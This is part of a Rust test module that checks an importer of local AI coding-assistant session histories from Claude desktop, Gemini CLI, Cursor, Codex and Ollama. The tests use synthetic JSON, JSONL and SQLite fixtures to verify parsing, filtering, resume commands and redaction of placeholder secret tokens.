        assert_eq!(file_uri_to_path("file:///c%3A/Users/x"), "c:/Users/x");
        assert_eq!(file_uri_to_path("file:///a%zz%"), "/a%zz%");
        assert_eq!(file_uri_to_path("file:///caf%C3"), "/caf\u{fffd}");
    }

    #[test]
    fn claude_desktop_code_and_cowork_sessions_discover_without_export_and_skip_tombstones_and_null_manifests(
    ) {
        let root = tmp_dir("claude-desk");

        // 1. Code tab session (`claude-code-sessions/org1/ws1/local_s1.json` + `.claude/projects/p/cli-uuid.jsonl`)
        let code_bucket = root.join("claude-code-sessions/org1/ws1");
        let s1_proj = code_bucket.join("local_s1/.claude/projects/-Users-dev-payments");
        std::fs::create_dir_all(&s1_proj).unwrap();
        let cli_uuid = "22222222-3333-4444-8555-666666666666";
        std::fs::write(
            code_bucket.join("local_s1.json"),
            format!(
                r#"{{"sessionId":"local_s1","cliSessionId":"{cli_uuid}","title":"Stripe Webhook Retry","cwd":"/Users/dev/payments","model":"claude-sonnet-5-5","updatedAt":1765000000000}}"#
            ),
        )
        .unwrap();
        std::fs::write(
            s1_proj.join(format!("{cli_uuid}.jsonl")),
            concat!(
                r#"{"type":"user","uuid":"u1","message":{"role":"user","content":"Implement exponential backoff for Stripe webhooks"}}"#,
                "\n",
                r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","role":"assistant","content":[{"type":"text","text":"Added jittered backoff with sk-ant-api03-AbCdEf0123456789xyz redacted."},{"type":"tool_use","name":"Edit","input":{"file_path":"src/webhook.rs"}}]}}"#,
                "\n"
            ),
        )
        .unwrap();

        // 2. Corrupted null-byte crash manifest (`local_crashed.json`) -> must be skipped safely
        std::fs::write(code_bucket.join("local_crashed.json"), vec![0u8; 64]).unwrap();

        // 3. Deleted session with tombstone (`local_gone.json` + `deleted_gone`) -> must be skipped
        std::fs::write(
            code_bucket.join("local_gone.json"),
            r#"{"sessionId":"local_gone","title":"Deleted Chat"}"#,
        )
        .unwrap();
        std::fs::write(code_bucket.join("deleted_gone"), "").unwrap();

        // 4. Cowork tab session (`local-agent-mode-sessions/acct/bucket/local_cw1.json` + `audit.jsonl`)
        let cowork_bucket = root.join("local-agent-mode-sessions/acct/bucket");
        let cw_dir = cowork_bucket.join("local_cw1");
        std::fs::create_dir_all(&cw_dir).unwrap();
        std::fs::write(
            cowork_bucket.join("local_cw1.json"),
            r#"{"sessionId":"local_cw1","title":"Quarterly Architecture Audit","userSelectedFolders":["/Users/dev/infra-docs"],"createdAt":"2026-11-20T10:00:00Z"}"#,
        )
        .unwrap();
        std::fs::write(
            cw_dir.join("audit.jsonl"),
            concat!(
                r#"{"role":"user","content":"Summarize the multi-region failover SLA","timestamp":"2026-11-20T10:00:01Z"}"#,
                "\n",
                r#"{"role":"assistant","content":"RTO is under 30 seconds across two active zones.","timestamp":"2026-11-20T10:00:05Z"}"#,
                "\n"
            ),
        )
        .unwrap();

        let (sessions, rep) = discover_claude_desktop_sessions(&root, 100);
        assert_eq!(sessions.len(), 2, "expected Code + Cowork sessions only");
        assert!(
            rep.unreadable_or_empty_files >= 1,
            "null-byte crash manifest noted"
        );

        let code_s = sessions
            .iter()
            .find(|s| s.title == "Stripe Webhook Retry")
            .unwrap();
        assert_eq!(code_s.source, ExternalAgentSource::ClaudeApp);
        assert_eq!(code_s.folder, "payments");
        assert_eq!(
            code_s.resume_cmd.as_deref(),
            Some("claude --resume 22222222-3333-4444-8555-666666666666")
        );
        assert_eq!(code_s.turns.len(), 2);
        assert!(code_s.turns[1].content.contains("[REDACTED_SECRET]"));
        assert_eq!(code_s.touched_files, vec!["src/webhook.rs".to_string()]);

        let cw_s = sessions
            .iter()
            .find(|s| s.title == "Quarterly Architecture Audit")
            .unwrap();
        assert_eq!(cw_s.folder, "infra-docs");
        assert_eq!(cw_s.turns.len(), 2);

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn gemini_cli_v045_jsonl_replays_in_place_updates_rewinds_patches_and_resolves_project_root() {
        let root = tmp_dir("gemini-v065");
        let tmp_root = root.join(".gemini/tmp");
        let slug_dir = tmp_root.join("mirk-engine-slug");
        let chats_dir = slug_dir.join("chats");
        std::fs::create_dir_all(&chats_dir).unwrap();
        std::fs::write(slug_dir.join(".project_root"), "/workspace/mirk-engine\n").unwrap();

        // Main session JSONL with in-place message id update, abandoned branch rewound via `$rewindTo`, and `$set` summary
        let main_jsonl = [
            r#"{"sessionId":"gem-sess-42","projectHash":"abcdef123456","startTime":"2026-11-10T09:00:00Z","kind":"main"}"#,
            r#"{"id":"u1","timestamp":"2026-11-10T09:00:01Z","type":"user","content":[{"text":"Inspect router.rs and optimize quantiles"}]}"#,
            r#"{"id":"g1","timestamp":"2026-11-10T09:00:02Z","type":"gemini","content":"","toolCalls":[{"name":"read_file","args":{"file_path":"src/router.rs"}}]}"#,
            // Gemini CLI re-appends `g1` when tool execution completes with model text
            r#"{"id":"g1","timestamp":"2026-11-10T09:00:04Z","type":"gemini","model":"gemini-4-neon","content":"Quantile calibration implemented.","toolCalls":[{"name":"read_file","args":{"file_path":"src/router.rs"}},{"name":"edit_file","args":{"path":"src/benchlm.rs"}}]}"#,
            // Abandoned turn later rewound by user (`/rewind`)
            r#"{"id":"u2_bad","timestamp":"2026-11-10T09:01:00Z","type":"user","content":"Delete everything"}"#,
            r#"{"id":"g2_bad","timestamp":"2026-11-10T09:01:02Z","type":"gemini","content":"Wait..."}"#,
            r#"{"$rewindTo":"u2_bad"}"#,
            // Replacement turn after rewind + `$set` summary
            r#"{"id":"u2_good","timestamp":"2026-11-10T09:02:00Z","type":"user","content":"Add unit tests for lineage supersession"}"#,
            r#"{"id":"g2_good","timestamp":"2026-11-10T09:02:05Z","type":"gemini","model":"gemini-4-neon","content":"Added 3 unit tests."}"#,
            r#"{"$set":{"summary":"Self-Calibrating Router Quantiles"}}"#,
        ]
        .join("\n");
        std::fs::write(chats_dir.join("session-2026-11-10-main.jsonl"), main_jsonl).unwrap();

        // Subagent JSONL (`kind: "subagent"`) -> must NOT be imported as a user conversation
        let sub_jsonl = [
            r#"{"sessionId":"gem-sub-99","projectHash":"abcdef123456","startTime":"2026-11-10T09:00:00Z","kind":"subagent"}"#,
            r#"{"id":"su1","type":"user","content":"internal subagent task"}"#,
        ]
        .join("\n");
        std::fs::write(chats_dir.join("session-2026-11-10-sub.jsonl"), sub_jsonl).unwrap();

        let (sessions, _) = scan_external_transcript_directory_with_report(
            &tmp_root,
            ExternalAgentSource::GeminiCli,
            50,
        );
        assert_eq!(
            sessions.len(),
            1,
            "subagent transcript must be filtered out"
        );
        let s = &sessions[0];
        assert_eq!(s.external_session_id, "gem-sess-42");
        assert_eq!(s.title, "Self-Calibrating Router Quantiles");
        assert_eq!(s.folder, "mirk-engine");
        assert_eq!(s.working_dir.as_deref(), Some("/workspace/mirk-engine"));
        assert_eq!(s.resume_cmd.as_deref(), Some("gemini --resume gem-sess-42"));
        assert_eq!(s.turns.len(), 4);
        assert_eq!(s.turns[1].content, "Quantile calibration implemented.");
        assert_eq!(
            s.turns[1].tool_actions,
            vec!["read_file".to_string(), "edit_file".to_string()]
        );
        assert_eq!(
            s.touched_files,
            vec!["src/benchlm.rs".to_string(), "src/router.rs".to_string()]
        );
        assert_eq!(
            s.turns[2].content,
            "Add unit tests for lineage supersession"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn cursor_and_antigravity_global_cursor_disk_kv_uses_indexed_composer_and_bubble_lookups() {
        let dir = tmp_dir("cursor-disk-kv");
        let db = dir.join("state.vscdb");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute(
                "CREATE TABLE cursorDiskKV (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB)",
                [],
            )
            .unwrap();
            // Insert unrelated noise keys before and after `composerData:` to verify range scan isolation
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES ('agentKv:blob:0001', ?1)",
                [r#"{"huge":"noise"}"#],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES ('checkpointId:9999', ?1)",
                [r#"{"diff":"noise"}"#],
            )
            .unwrap();

            let cid = "comp-7788";
            let comp_data = serde_json::json!({
                "composerId": cid,
                "name": "Zero-Export History Engine",
                "workspaceUri": "file:///Users/dev/mirk",
                "lastUpdatedAt": 1765100005000i64,
                "fullConversationHeadersOnly": [
                    {"bubbleId": "b-user-1", "type": 1},
                    {"bubbleId": "b-tool-1", "type": 2},
                    {"bubbleId": "b-ai-1", "type": 2}
                ]
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("composerData:{cid}"), comp_data.to_string()],
            )
            .unwrap();

            // User bubble stored with Lexical `richText` JSON tree
            let b_user = serde_json::json!({
                "bubbleId": "b-user-1",
                "type": 1,
                "richText": serde_json::json!({
                    "root": {
                        "children": [{
                            "type": "paragraph",
                            "children": [{"text": "Read Cursor composerData without export token ghp_0123456789abcdefABCDEF0123456789abcd"}]
                        }]
                    }
                }).to_string(),
                "context": {
                    "fileSelections": [{"uri": {"fsPath": "/Users/dev/mirk/crates/mirk-bridge/src/session_importer.rs"}}]
                }
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-user-1"), b_user.to_string()],
            )
            .unwrap();

            // Tool-only bubble folded into next AI reply
            let b_tool = serde_json::json!({
                "bubbleId": "b-tool-1",
                "type": 2,
                "text": "",
                "toolFormerData": {
                    "name": "edit_file",
                    "rawArgs": r#"{"file_path":"apps/studio/public/app.js"}"#
                }
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-tool-1"), b_tool.to_string()],
            )
            .unwrap();

            let b_ai = serde_json::json!({
                "bubbleId": "b-ai-1",
                "type": 2,
                "text": "Indexed range query on cursorDiskKV is live.",
                "modelInfo": {"modelName": "claude-sonnet-5-5"}
            });
            conn.execute(
                "INSERT INTO cursorDiskKV VALUES (?1, ?2)",
                [format!("bubbleId:{cid}:b-ai-1"), b_ai.to_string()],
            )
            .unwrap();
        }

        let sessions = parse_ide_global_cursor_disk_kv(&db, ExternalAgentSource::CursorIde, 50);
        assert_eq!(sessions.len(), 1);
        let s = &sessions[0];
        assert_eq!(s.title, "Zero-Export History Engine");
        assert_eq!(s.folder, "mirk");
        assert_eq!(s.working_dir.as_deref(), Some("/Users/dev/mirk"));
        assert_eq!(s.turns.len(), 2);
        assert!(s.turns[0].content.contains("[REDACTED_SECRET]"));
        assert_eq!(s.turns[1].tool_actions, vec!["edit_file".to_string()]);
        assert_eq!(s.turns[1].model_hint.as_deref(), Some("claude-sonnet-5-5"));
        assert!(s
            .touched_files
            .contains(&"apps/studio/public/app.js".to_string()));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn codex_response_item_tools_and_apply_patch() {
        // Local Codex rollout with `turn_context`, `custom_tool_call` (`apply_patch`), and trailing interrupted `event_msg`
        let rollout = [
            r#"{"timestamp":"2026-11-15T12:00:00Z","type":"session_meta","payload":{"id":"cdx-roll-7","cwd":"/repo/core"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:01Z","type":"turn_context","payload":{"cwd":"/repo/core","model":"gpt-6-2-astra"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:02Z","type":"response_item","payload":{"type":"message","role":"developer","content":[{"type":"input_text","text":"HIDDEN SYSTEM PROMPT"}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:03Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"Patch router quantiles"}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:04Z","type":"response_item","payload":{"type":"custom_tool_call","name":"apply_patch","input":"*** Begin Patch\n*** Update File: crates/mirk-core/src/router.rs\n*** End Patch"}}"#,
            r#"{"timestamp":"2026-11-15T12:00:05Z","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"Updated router quantiles."}]}}"#,
            r#"{"timestamp":"2026-11-15T12:00:06Z","type":"event_msg","payload":{"type":"user_message","message":"Also verify clippy"}}"#,
        ]
        .join("\n");
        let local_s = parse_generic_agent_jsonl_str(
            Path::new("rollout.jsonl"),
            &rollout,
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_eq!(
            local_s.turns.len(),
            3,
            "developer skipped, trailing event_msg recovered"
        );
        assert_eq!(
            local_s.turns[1].tool_actions,
            vec!["apply_patch".to_string()]
        );
        assert_eq!(
            local_s.turns[1].model_hint.as_deref(),
            Some("gpt-6-2-astra")
        );
        assert_eq!(
            local_s.touched_files,
            vec!["crates/mirk-core/src/router.rs".to_string()]
        );
    }

    #[test]
    fn ollama_desktop_sqlite_reads_chats_messages_and_tool_calls_readonly() {
        let dir = tmp_dir("ollama-db");
        let db = dir.join("db.sqlite");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute_batch(
                "CREATE TABLE chats (id TEXT PRIMARY KEY, title TEXT, created_at TEXT, updated_at TEXT);
                 CREATE TABLE messages (id INTEGER PRIMARY KEY, chat_id TEXT, role TEXT, content TEXT, model TEXT, created_at TEXT);
                 CREATE TABLE tool_calls (id INTEGER PRIMARY KEY, message_id INTEGER, function_name TEXT);",
            )
            .unwrap();
            conn.execute(
                "INSERT INTO chats VALUES ('c-900', 'Local Qwen Refactor', '2026-11-01T10:00:00Z', '2026-11-01T10:05:00Z')",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO messages VALUES (1, 'c-900', 'user', 'Optimize matrix multiplication in Rust', NULL, '2026-11-01T10:00:01Z')",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO messages VALUES (2, 'c-900', 'assistant', 'Used SIMD tiling for 4x speedup.', 'qwen4:35b-a3b', '2026-11-01T10:00:08Z')",
                [],
            )
            .unwrap();
            conn.execute("INSERT INTO tool_calls VALUES (10, 2, 'cargo_bench')", [])
                .unwrap();
        }

        let sessions = parse_ollama_desktop_sqlite(&db, 50);
        assert_eq!(sessions.len(), 1);
        let s = &sessions[0];
        assert_eq!(s.source, ExternalAgentSource::OllamaApp);
        assert_eq!(s.external_session_id, "ollama-c-900");
        assert_eq!(s.title, "Local Qwen Refactor");
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.turns[1].model_hint.as_deref(), Some("qwen4:35b-a3b"));
        assert_eq!(s.turns[1].tool_actions, vec!["cargo_bench".to_string()]);

        let _ = std::fs::remove_dir_all(&dir);
    }
}
